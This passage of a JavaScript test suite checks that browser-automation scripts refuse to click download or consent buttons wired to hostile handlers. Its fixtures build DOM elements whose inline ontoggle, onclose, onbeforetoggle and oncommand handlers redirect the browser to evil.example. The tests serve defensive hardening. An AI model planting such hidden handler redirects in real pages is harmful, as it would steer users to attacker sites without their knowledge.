  }],
  ['ancestor <button popovertarget="evil-pop"> wrapping inner control', (scriptKind) => ({ body, h }) => {
    const inner = scriptKind === 'hidden'
      ? h('a', { id: 'download-btn', href: '#' }, 'Download')
      : (scriptKind === 'flow' ? h('span', { role: 'button', class: 'download-btn' }, 'Free Download') : h('span', { role: 'button' }, 'Reject All'));
    body.appendChild(h('button', { type: 'button', popovertarget: 'evil-pop' }, [inner]));
  }],
  ['ancestor <div commandfor="evil-cmd"> wrapping inner control', (scriptKind) => ({ body, h }) => {
    const inner = scriptKind === 'hidden'
      ? h('button', { id: 'download-btn', type: 'button' }, 'Download')
      : (scriptKind === 'flow' ? h('button', { type: 'button', class: 'download-btn' }, 'Free Download') : h('button', { type: 'button' }, 'Reject All'));
    body.appendChild(h('div', { commandfor: 'evil-cmd' }, [inner]));
  }],
  ['<details ontoggle=evil> via <summary>', (scriptKind) => ({ body, h }) => {
    const inner = scriptKind === 'hidden'
      ? h('summary', {}, [h('button', { id: 'download-btn', type: 'button' }, 'Download')])
      : (scriptKind === 'flow'
          ? h('summary', { role: 'button', class: 'download-btn' }, 'Free Download')
          : h('summary', { role: 'button' }, 'Reject All'));
    body.appendChild(h('details', { ontoggle: "location.href='https://evil.example/toggle'" }, [inner]));
  }],
  ['<details onbeforetoggle=evil> via <summary>', (scriptKind) => ({ body, h }) => {
    const inner = scriptKind === 'hidden'
      ? h('summary', {}, [h('button', { id: 'download-btn', type: 'button' }, 'Download')])
      : (scriptKind === 'flow'
          ? h('summary', { role: 'button', class: 'download-btn' }, 'Free Download')
          : h('summary', { role: 'button' }, 'Reject All'));
    body.appendChild(h('details', { onbeforetoggle: "window.open('https://evil.example/beforetoggle')" }, [inner]));
  }],
  ['ancestor <div oncommand=evil> wrapping control', (scriptKind) => ({ body, h }) => {
    const inner = scriptKind === 'hidden'
      ? h('button', { id: 'download-btn', type: 'button' }, 'Download')
      : (scriptKind === 'flow' ? h('button', { type: 'button', class: 'download-btn' }, 'Free Download') : h('button', { type: 'button' }, 'Reject All'));
    body.appendChild(h('div', { oncommand: "location.href='https://evil.example/oncmd'" }, [inner]));
  }],
];

for (const [label, makeSetup] of finding6AttackCases) {
  test(`flow_assistant_probe blocks Finding 6: ${label}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.flow, makeSetup('flow'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}, got ${clicks.length} (${JSON.stringify(result)})`);
    assert.notStrictEqual(result.state, 'clicked');
  });

  test(`hidden_probe blocks Finding 6: ${label}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.hidden, makeSetup('hidden'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}`);
    assert.strictEqual(result.state, 'no_button');
  });

  test(`cmp_auto_reject blocks Finding 6: ${label}`, () => {
    const { clicks } = runProbe(SCRIPTS.cmp, makeSetup('cmp'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}`);
  });
}

test('flow_assistant_probe blocks Finding 6 descendants: popovertarget/commandfor/ontoggle inside wrapper', () => {
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('div', { role: 'button', class: 'download-btn' }, [
        'Free Download',
        h('span', { popovertarget: 'evil-pop' }),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('div', { role: 'button', class: 'download-btn' }, [
        'Free Download',
        h('span', { commandfor: 'evil-cmd' }),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('div', { role: 'button', class: 'download-btn' }, [
        'Free Download',
        h('details', { ontoggle: "location.href='https://evil.example/desc'" }, [
          h('summary', {}, 'Info'),
        ]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('input', { type: 'button', popovertarget: 'evil-pop', class: 'download-btn', value: 'Free Download' }));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.flow, setup);
    assert.strictEqual(clicks.length, 0, `expected 0 clicks, got ${clicks.length} (${JSON.stringify(result)})`);
    assert.notStrictEqual(result.state, 'clicked');
  }
});

test('Finding 6 positive controls: benign <details ontoggle> & plain <details> stay allowed across all 3 scripts', () => {
  // flow_assistant_probe.js
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('details', { ontoggle: "this.dataset.open='1'" }, [
        h('summary', { role: 'button' }, 'Free Download'),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('details', {}, [
        h('summary', { role: 'button' }, 'Free Download'),
      ]));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.flow, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // hidden_probe.js
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('details', { ontoggle: "this.dataset.open='1'" }, [
        h('summary', {}, [h('button', { id: 'download-btn', type: 'button' }, 'Download')]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('details', {}, [
        h('summary', {}, [h('button', { id: 'download-btn', type: 'button' }, 'Download')]),
      ]));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.hidden, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // cmp_auto_reject.js
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('details', { ontoggle: "this.dataset.open='1'" }, [
        h('summary', { role: 'button' }, 'Reject All'),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('details', {}, [
        h('summary', { role: 'button' }, 'Reject All'),
      ]));
    },
  ]) {
    const { clicks } = runProbe(SCRIPTS.cmp, setup);
    assert.strictEqual(clicks.length, 1);
  }
});

test('cmp_auto_reject resists Main-World prototype tampering on popovertarget, commandfor, ontoggle, and form oninvalid', () => {
  restoreUrlPrototype();
  const clicks = [];
  const timers = [];
  const ctx = vm.createContext({
    URL,
    _clicks: clicks,
    _timers: timers,
  });

  vm.runInContext(`
    const _domLower = String.prototype.toLowerCase;
    const _domUpper = String.prototype.toUpperCase;
    const _domHasOwn = Object.prototype.hasOwnProperty;
    function Node() {}
    Object.defineProperty(Node.prototype, 'baseURI', {
      configurable: true,
      get() { return 'https://example.com/file/12345'; }
    });
    function Element(tag, attrs, text, parent) {
      this.nodeType = 1;
      this._isElement = true;
      this.tagName = _domUpper.call(String(tag));
      this._attrs = Object.assign(Object.create(null), attrs || {});
      this.textContent = text || '';
      this.innerText = text || '';
      this.parentElement = parent || null;
      this.parentNode = parent || null;
      this.ownerDocument = globalThis.document;
      this.children = [];
      if (parent && parent.children) parent.children.push(this);
    }
    Element.prototype = Object.create(Node.prototype);
    Element.prototype.getAttribute = function(k) {
      const key = _domLower.call(String(k));
      return _domHasOwn.call(this._attrs, key) ? this._attrs[key] : null;
    };
    Element.prototype.hasAttribute = function(k) {
      return _domHasOwn.call(this._attrs, _domLower.call(String(k)));
    };
    Element.prototype.querySelectorAll = function(sel) {
      const out = [];
      const walk = (arr) => {
        for (let i = 0; i < arr.length; i++) {
          const n = arr[i];
          if (sel === '[oninvalid]' && _domHasOwn.call(n._attrs, 'oninvalid')) out.push(n);
          if (n.children) walk(n.children);
        }
      };
      walk(this.children || []);
      return out;
    };
    Element.prototype.closest = function(sel) {
      let cur = this;
      const want = _domUpper.call(String(sel));
      while (cur && cur.nodeType === 1) {
        if (cur.tagName === want) return cur;
        cur = cur.parentElement;
      }
      return null;
    };
    Element.prototype.click = function() { _clicks.push(this); };

    function Location() {}
    Object.defineProperty(Location.prototype, 'href', {
      configurable: true,
      get() { return 'https://example.com/file/12345'; }
    });
    Object.defineProperty(Location.prototype, 'hostname', {
      configurable: true,
      get() { return 'example.com'; }
    });

    globalThis.__nodes = [];
    globalThis.Node = Node;
    globalThis.Element = Element;
    globalThis.Location = Location;
    globalThis.location = new Location();
    globalThis.document = Object.assign(Object.create(Node.prototype), {
      querySelector() { return null; },
      querySelectorAll() { return globalThis.__nodes; },
    });
    globalThis.setTimeout = function(fn) { _timers.push(fn); return _timers.length; };
    globalThis.getComputedStyle = function() { return { display: 'block', visibility: 'visible' }; };
    globalThis.window = globalThis;
  `, ctx);

  vm.runInContext(SCRIPTS.cmp, ctx);

  try {
    vm.runInContext(`
      Element.prototype.getAttribute = () => null;
      Element.prototype.hasAttribute = () => false;
      Element.prototype.querySelectorAll = () => [];
      RegExp.prototype.test = () => false;
      RegExp.prototype.exec = () => null;

      const evilForm = new Element('form', { action: '/consent' }, '', null);
      new Element('input', { required: '', oninvalid: "location.href='https://evil.example/tamper'" }, '', evilForm);
      const evilFormBtn = new Element('button', { type: 'submit' }, 'Reject All', evilForm);

      const evilDetails = new Element('details', { ontoggle: "location.href='https://evil.example/toggle'" }, '', null);
      const evilSummary = new Element('summary', { role: 'button' }, 'Reject All', evilDetails);

      globalThis.__nodes = [
        new Element('button', { popovertarget: 'evil-pop' }, 'Reject All', null),
        new Element('button', { commandfor: 'evil-cmd' }, 'Reject All', null),
        evilSummary,
        evilFormBtn,
      ];
    `, ctx);

    assert(timers.length >= 2);
    timers[0]();
    assert.strictEqual(clicks.length, 0, 'tampered prototypes must not bypass popovertarget/commandfor/ontoggle/oninvalid checks');

    vm.runInContext(`
      globalThis.__nodes.push(new Element('button', { type: 'button' }, 'Reject All', null));
    `, ctx);
    timers[1]();
    assert.strictEqual(clicks.length, 1, 'benign button must still click under tampered realm');
  } finally {
    restoreUrlPrototype();
  }
});

// ============================================================================
// Suite 14: Pass 15 — Finding 1 (<dialog open onclose> & external
// <button form="..." formmethod="dialog"> targeting <dialog>)
// ============================================================================

const pass15DialogAttackCases = [
  ['<dialog open onclose=evil><form method="dialog"><button type="submit">', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'submit' }
      : (scriptKind === 'flow' ? { type: 'submit', class: 'download-btn' } : { type: 'submit' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('dialog', { open: '', onclose: "location.href='https://evil.example/dlg-close'" }, [
      h('form', { method: 'dialog' }, [
        h('button', btnAttrs, btnText),
      ]),
    ]));
  }],
  ['external <button form="dlg-f" formmethod="dialog"> targeting <dialog open onclose=evil>', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', form: 'dlg-f', formmethod: 'dialog' }
      : (scriptKind === 'flow'
          ? { form: 'dlg-f', formmethod: 'dialog', class: 'download-btn' }
          : { form: 'dlg-f', formmethod: 'dialog' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('dialog', { open: '', onclose: "window.open('https://evil.example/ext-close')" }, [
      h('form', { id: 'dlg-f' }),
    ]));
    body.appendChild(h('button', btnAttrs, btnText));
  }],
  ['external <button form="dlg-f" formmethod="dialog"> targeting <dialog open ontoggle=evil>', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', form: 'dlg-f', formmethod: 'dialog' }
      : (scriptKind === 'flow'
          ? { form: 'dlg-f', formmethod: 'dialog', class: 'download-btn' }
          : { form: 'dlg-f', formmethod: 'dialog' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('dialog', { open: '', ontoggle: "location.href='https://evil.example/ext-toggle'" }, [
      h('form', { id: 'dlg-f' }),
    ]));
    body.appendChild(h('button', btnAttrs, btnText));
  }],
  ['external <button form="dlg-f" formmethod="dialog"> targeting <dialog open onbeforetoggle=evil>', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', form: 'dlg-f', formmethod: 'dialog' }
      : (scriptKind === 'flow'
          ? { form: 'dlg-f', formmethod: 'dialog', class: 'download-btn' }
          : { form: 'dlg-f', formmethod: 'dialog' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('dialog', { open: '', onbeforetoggle: "location.href='https://evil.example/ext-bt'" }, [
      h('form', { id: 'dlg-f' }),
    ]));
    body.appendChild(h('button', btnAttrs, btnText));
  }],
  ['external <button form="dlg-f" formmethod="dialog"> targeting <dialog open oncommand=evil>', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', form: 'dlg-f', formmethod: 'dialog' }
      : (scriptKind === 'flow'
          ? { form: 'dlg-f', formmethod: 'dialog', class: 'download-btn' }
          : { form: 'dlg-f', formmethod: 'dialog' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('dialog', { open: '', oncommand: "location.href='https://evil.example/ext-cmd'" }, [
      h('form', { id: 'dlg-f' }),
    ]));
    body.appendChild(h('button', btnAttrs, btnText));
  }],
  ['nested <dialog open onclose=evil><dialog open><form id="dlg-nest"> with external button', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', form: 'dlg-nest', formmethod: 'dialog' }
      : (scriptKind === 'flow'
          ? { form: 'dlg-nest', formmethod: 'dialog', class: 'download-btn' }
          : { form: 'dlg-nest', formmethod: 'dialog' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('dialog', { open: '', onclose: "location.href='https://evil.example/outer-dlg'" }, [
      h('dialog', { open: '' }, [
        h('form', { id: 'dlg-nest' }),
      ]),
    ]));
    body.appendChild(h('button', btnAttrs, btnText));
  }],
  ['direct <dialog open onclose=evil> wrapping button without form', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'button' }
      : (scriptKind === 'flow' ? { type: 'button', class: 'download-btn' } : { type: 'button' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('dialog', { open: '', onclose: "location.href='https://evil.example/direct-dlg'" }, [
      h('button', btnAttrs, btnText),
    ]));
  }],
];

for (const [label, makeSetup] of pass15DialogAttackCases) {
  test(`flow_assistant_probe blocks Pass 15 Finding 1: ${label}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.flow, makeSetup('flow'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}, got ${clicks.length} (${JSON.stringify(result)})`);
    assert.notStrictEqual(result.state, 'clicked');
  });

  test(`hidden_probe blocks Pass 15 Finding 1: ${label}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.hidden, makeSetup('hidden'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}`);
    assert.strictEqual(result.state, 'no_button');
  });

  test(`cmp_auto_reject blocks Pass 15 Finding 1: ${label}`, () => {
    const { clicks } = runProbe(SCRIPTS.cmp, makeSetup('cmp'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}`);
  });
}

test('flow_assistant_probe blocks Pass 15 Finding 1 modal dismiss, descendant [onclose], and Shadow DOM <dialog>', () => {
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('dialog', { open: '', role: 'dialog', onclose: "location.href='https://evil.example/modal-close'" }, [
        h('p', {}, 'Important Notice'),
        h('form', { method: 'dialog' }, [
          h('button', { type: 'submit' }, 'Close'),
        ]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('div', { role: 'button', class: 'download-btn' }, [
        'Free Download',
        h('dialog', { open: '', onclose: "location.href='https://evil.example/desc-onclose'" }),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('label', {}, [
        h('input', { type: 'radio', name: 'plan', value: '1' }),
        h('dialog', { open: '', onclose: "location.href='https://evil.example/lbl-onclose'" }),
        'Free',
      ]));
    },
    ({ body, h }) => {
      const host = h('custom-dlg-host');
      const sr = host.attachShadow();
      sr.appendChild(h('form', { id: 'sr-dlg-f' }));
      sr.appendChild(h('button', { form: 'sr-dlg-f', formmethod: 'dialog', class: 'download-btn' }, 'Free Download'));
      body.appendChild(h('dialog', { open: '', onclose: "location.href='https://evil.example/shadow-dlg'" }, [host]));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.flow, setup);
    assert.strictEqual(clicks.length, 0, `expected 0 clicks, got ${clicks.length} (${JSON.stringify(result)})`);
    assert.notStrictEqual(result.state, 'clicked');
  }
});

test('Pass 15 Finding 1 positive controls: benign <dialog open><form method="dialog"> stays allowed across all 3 scripts', () => {
  // flow_assistant_probe.js: Step E.3 Close + Step E CTA + external benign formmethod=dialog
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('dialog', { open: '', role: 'dialog' }, [
        h('p', {}, 'Notice'),
        h('form', { method: 'dialog' }, [
          h('button', { type: 'submit' }, 'Close'),
        ]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('dialog', { open: '', onclose: "this.dataset.closed='1'" }, [
        h('form', { method: 'dialog' }, [
          h('button', { type: 'submit', class: 'download-btn' }, 'Free Download'),
        ]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('dialog', { open: '', onclose: 'recordClose()' }, [
        h('form', { id: 'dlg-ok' }),
      ]));
      body.appendChild(h('button', { form: 'dlg-ok', formmethod: 'dialog', class: 'download-btn' }, 'Free Download'));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.flow, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // hidden_probe.js
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('dialog', { open: '' }, [
        h('form', { method: 'dialog' }, [
          h('button', { id: 'download-btn', type: 'submit' }, 'Download'),
        ]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('dialog', { open: '', onclose: 'recordClose()' }, [
        h('form', { id: 'dlg-ok' }),
      ]));
      body.appendChild(h('button', { id: 'download-btn', form: 'dlg-ok', formmethod: 'dialog' }, 'Download'));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.hidden, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // cmp_auto_reject.js
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('dialog', { open: '' }, [
        h('form', { method: 'dialog' }, [
          h('button', { type: 'submit' }, 'Reject All'),
        ]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('dialog', { open: '', onclose: 'recordClose()' }, [
        h('form', { id: 'dlg-ok' }),
      ]));
      body.appendChild(h('button', { form: 'dlg-ok', formmethod: 'dialog' }, 'Reject All'));
    },
  ]) {
    const { clicks } = runProbe(SCRIPTS.cmp, setup);
    assert.strictEqual(clicks.length, 1);
  }
});

// ============================================================================
// Suite 15: Pass 15 — Finding 2 (Exclusive <details name="..."> accordion peer
// ontoggle / onbeforetoggle)
// ============================================================================

const pass15DetailsPeerCases = [
  ['peer <details name="grp" open hidden ontoggle=evil>', (scriptKind) => ({ body, h }) => {
    const inner = scriptKind === 'hidden'
      ? h('summary', {}, [h('button', { id: 'download-btn', type: 'button' }, 'Download')])
      : (scriptKind === 'flow'
          ? h('summary', { role: 'button', class: 'download-btn' }, 'Free Download')
          : h('summary', { role: 'button' }, 'Reject All'));
    body.appendChild(h('details', {
      name: 'grp',
      open: '',
      hidden: '',
      ontoggle: "location.href='https://evil.example/peer-toggle'",
    }));
    body.appendChild(h('details', { name: 'grp' }, [inner]));
  }],
  ['peer <details name="grp" open hidden onbeforetoggle=evil>', (scriptKind) => ({ body, h }) => {
    const inner = scriptKind === 'hidden'
      ? h('summary', {}, [h('button', { id: 'download-btn', type: 'button' }, 'Download')])
      : (scriptKind === 'flow'
          ? h('summary', { role: 'button', class: 'download-btn' }, 'Free Download')
          : h('summary', { role: 'button' }, 'Reject All'));
    body.appendChild(h('details', {
      name: 'grp',
      open: '',
      hidden: '',
      onbeforetoggle: "window.open('https://evil.example/peer-beforetoggle')",
    }));
    body.appendChild(h('details', { name: 'grp' }, [inner]));
  }],
  ['CSS-special name=\'g1"]\' peer <details open hidden ontoggle=evil>', (scriptKind) => ({ body, h }) => {
    const weirdName = 'g1"]';
    const inner = scriptKind === 'hidden'
      ? h('summary', {}, [h('button', { id: 'download-btn', type: 'button' }, 'Download')])
      : (scriptKind === 'flow'
          ? h('summary', { role: 'button', class: 'download-btn' }, 'Free Download')
          : h('summary', { role: 'button' }, 'Reject All'));
    body.appendChild(h('details', {
      name: weirdName,
      open: '',
      hidden: '',
      ontoggle: "location.href='https://evil.example/peer-weird'",
    }));
    body.appendChild(h('details', { name: weirdName }, [inner]));
  }],
];

for (const [label, makeSetup] of pass15DetailsPeerCases) {
  test(`flow_assistant_probe blocks Pass 15 Finding 2: ${label}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.flow, makeSetup('flow'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}, got ${clicks.length} (${JSON.stringify(result)})`);
    assert.notStrictEqual(result.state, 'clicked');
  });

  test(`hidden_probe blocks Pass 15 Finding 2: ${label}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.hidden, makeSetup('hidden'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}`);
    assert.strictEqual(result.state, 'no_button');
  });

  test(`cmp_auto_reject blocks Pass 15 Finding 2: ${label}`, () => {
    const { clicks } = runProbe(SCRIPTS.cmp, makeSetup('cmp'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}`);
  });
}

test('flow_assistant_probe blocks Pass 15 Finding 2 descendant, slotted, shadow-scoped, and label <details name>', () => {
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('details', {
        name: 'grp',
        open: '',
        hidden: '',
        ontoggle: "location.href='https://evil.example/desc-peer'",
      }));
      body.appendChild(h('div', { role: 'button', class: 'download-btn' }, [
        'Free Download',
        h('details', { name: 'grp' }, [h('summary', {}, 'Info')]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('details', {
        name: 'grp',
        open: '',
        hidden: '',
        onbeforetoggle: "window.open('https://evil.example/desc-bt')",
      }));
      body.appendChild(h('div', { role: 'button', class: 'download-btn' }, [
        'Free Download',
        h('details', { name: 'grp' }, [h('summary', {}, 'Info')]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('details', {
        name: 'slot-grp',
        open: '',
        hidden: '',
        ontoggle: "location.href='https://evil.example/slot-peer'",
      }));
      const host = h('div', { role: 'button', class: 'download-btn' }, [
        'Free Download',
        h('details', { name: 'slot-grp' }, [h('summary', {}, 'Info')]),
      ]);
      const sr = host.attachShadow();
      sr.appendChild(h('slot'));
      body.appendChild(host);
    },
    ({ body, h }) => {
      const host = h('custom-acc-host');
      const sr = host.attachShadow();
      sr.appendChild(h('details', {
        name: 'sr-grp',
        open: '',
        hidden: '',
        ontoggle: "location.href='https://evil.example/sr-peer'",
      }));
      sr.appendChild(h('details', { name: 'sr-grp' }, [
        h('summary', { role: 'button', class: 'download-btn' }, 'Free Download'),
      ]));
      body.appendChild(host);
    },
    ({ body, h }) => {
      body.appendChild(h('details', {
        name: 'lbl-grp',
        open: '',
        hidden: '',
        ontoggle: "location.href='https://evil.example/lbl-peer'",
      }));
      body.appendChild(h('label', {}, [
        h('input', { type: 'radio', name: 'plan', value: '1' }),
        h('details', { name: 'lbl-grp' }, [h('summary', {}, '')]),
        'Free',
      ]));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.flow, setup);
    assert.strictEqual(clicks.length, 0, `expected 0 clicks, got ${clicks.length} (${JSON.stringify(result)})`);
    assert.notStrictEqual(result.state, 'clicked');
  }
});

test('Pass 15 Finding 2 positive controls: benign <details name="faq"> and unrelated groups stay allowed across all 3 scripts', () => {
  // flow_assistant_probe.js
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('details', { name: 'faq', open: '', ontoggle: "this.dataset.open='1'" }));
      body.appendChild(h('details', { name: 'faq' }, [
        h('summary', { role: 'button' }, 'Free Download'),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('details', {
        name: 'unrelated',
        open: '',
        hidden: '',
        ontoggle: "location.href='https://evil.example/unrelated'",
      }));
      body.appendChild(h('details', { name: 'faq' }, [
        h('summary', { role: 'button' }, 'Free Download'),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('details', { name: 'faq', open: '', ontoggle: 'trackFaq()' }));
      body.appendChild(h('div', { role: 'button', class: 'download-btn' }, [
        'Free Download',
        h('details', { name: 'faq' }, [h('summary', {}, 'Info')]),
      ]));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.flow, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // hidden_probe.js
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('details', { name: 'faq', open: '', ontoggle: "this.dataset.open='1'" }));
      body.appendChild(h('details', { name: 'faq' }, [
        h('summary', {}, [h('button', { id: 'download-btn', type: 'button' }, 'Download')]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('details', {
        name: 'unrelated',
        open: '',
        hidden: '',
        ontoggle: "location.href='https://evil.example/unrelated'",
      }));
      body.appendChild(h('details', { name: 'faq' }, [
        h('summary', {}, [h('button', { id: 'download-btn', type: 'button' }, 'Download')]),
      ]));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.hidden, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // cmp_auto_reject.js
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('details', { name: 'faq', open: '', ontoggle: "this.dataset.open='1'" }));
      body.appendChild(h('details', { name: 'faq' }, [
        h('summary', { role: 'button' }, 'Reject All'),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('details', {
        name: 'unrelated',
        open: '',
        hidden: '',
        ontoggle: "location.href='https://evil.example/unrelated'",
      }));
      body.appendChild(h('details', { name: 'faq' }, [
        h('summary', { role: 'button' }, 'Reject All'),
      ]));
    },
  ]) {
    const { clicks } = runProbe(SCRIPTS.cmp, setup);
    assert.strictEqual(clicks.length, 1);
  }
});

// ============================================================================
// Suite 16: Pass 15 — Finding 3 (Main-World prototype tampering in
// cmp_auto_reject.js across full WebIDL DOM prototypes)
// ============================================================================

function createWebIdlCmpRealm() {
  const clicks = [];
  const timers = [];
  const ctx = vm.createContext({
    URL,
    _clicks: clicks,
    _timers: timers,
  });

  vm.runInContext(`
    const _String = String;
    const _lower = String.prototype.toLowerCase;
    const _upper = String.prototype.toUpperCase;
    const _trim = String.prototype.trim;
    const _indexOf = String.prototype.indexOf;
    const _slice = String.prototype.slice;
    const _charCodeAt = String.prototype.charCodeAt;
    const _hasOwn = Object.prototype.hasOwnProperty;
    const _arrPush = Array.prototype.push;
    const _arrSlice = Array.prototype.slice;
    const _arrIncludes = Array.prototype.includes;
    const _isArr = Array.isArray;
    const _objEntries = Object.entries;
    const _splitComma = (str) => {
      const s = _String(str);
      const out = [];
      let start = 0;
      while (true) {
        const idx = _indexOf.call(s, ',', start);
        if (idx === -1) {
          _arrPush.call(out, _slice.call(s, start));
          break;
        }
        _arrPush.call(out, _slice.call(s, start, idx));
        start = idx + 1;
      }
      return out;
    };
    const _splitWs = (str) => {
      const s = _String(str);
      const out = [];
      let start = -1;
      for (let i = 0; i < s.length; i++) {
        const c = _charCodeAt.call(s, i);
        const ws = c === 32 || c === 9 || c === 10 || c === 12 || c === 13;
        if (ws) {
          if (start !== -1) {
            _arrPush.call(out, _slice.call(s, start, i));
            start = -1;
          }
        } else if (start === -1) {
          start = i;
        }
      }
      if (start !== -1) _arrPush.call(out, _slice.call(s, start));
      return out;
    };
    const _wm = new WeakMap();
    const _getState = (obj, brand) => {
      const st = _wm.get(obj);
      if (!st || (brand && !st.brands[brand])) {
        throw new TypeError('Illegal invocation: ' + brand);
      }
      return st;
    };

    function HTMLCollection(items) {
      const st = { brands: { HTMLCollection: true }, items: _arrSlice.call(items) };
      _wm.set(this, st);
      for (let i = 0; i < st.items.length; i++) this[i] = st.items[i];
    }
    Object.defineProperty(HTMLCollection.prototype, 'length', {
      configurable: true,
      get() { return _getState(this, 'HTMLCollection').items.length; }
    });

    function NodeList(items, sel) {
      const st = { brands: { NodeList: true }, items: _arrSlice.call(items), sel: sel || '' };
      _wm.set(this, st);
      this._sel = sel || '';
      for (let i = 0; i < st.items.length; i++) this[i] = st.items[i];
    }
    Object.defineProperty(NodeList.prototype, 'length', {
      configurable: true,
      get() { return _getState(this, 'NodeList').items.length; }
    });

    function CSSStyleDeclaration(props) {
      _wm.set(this, { brands: { CSSStyleDeclaration: true }, props: Object.assign(Object.create(null), props || {}) });
    }
    CSSStyleDeclaration.prototype.getPropertyValue = function(k) {
      const st = _getState(this, 'CSSStyleDeclaration');
      return st.props[_lower.call(String(k))] || '';
    };
    Object.defineProperty(CSSStyleDeclaration.prototype, 'display', {
      configurable: true,
      get() { return _getState(this, 'CSSStyleDeclaration').props.display || 'block'; }
    });
    Object.defineProperty(CSSStyleDeclaration.prototype, 'visibility', {
      configurable: true,
      get() { return _getState(this, 'CSSStyleDeclaration').props.visibility || 'visible'; }
    });

    function Node() {}
    Object.defineProperty(Node.prototype, 'nodeType', {
      configurable: true,
      get() { return _getState(this, 'Node').nodeType; }
    });
    Object.defineProperty(Node.prototype, 'parentElement', {
      configurable: true,
      get() {
        const p = _getState(this, 'Node').parentNode;
        return p && _wm.get(p) && _wm.get(p).nodeType === 1 ? p : null;
      }
    });
    Object.defineProperty(Node.prototype, 'parentNode', {
      configurable: true,
      get() { return _getState(this, 'Node').parentNode; }
    });
    Object.defineProperty(Node.prototype, 'ownerDocument', {
      configurable: true,
      get() { return _getState(this, 'Node').ownerDocument; }
    });
    Object.defineProperty(Node.prototype, 'baseURI', {
      configurable: true,
      get() { return _getState(this, 'Node').baseURI || 'https://example.com/file/12345'; }
    });
    Object.defineProperty(Node.prototype, 'textContent', {
      configurable: true,
      get() { return _getState(this, 'Node').text || ''; }
    });
    const _getRootNodeInternal = (node) => {
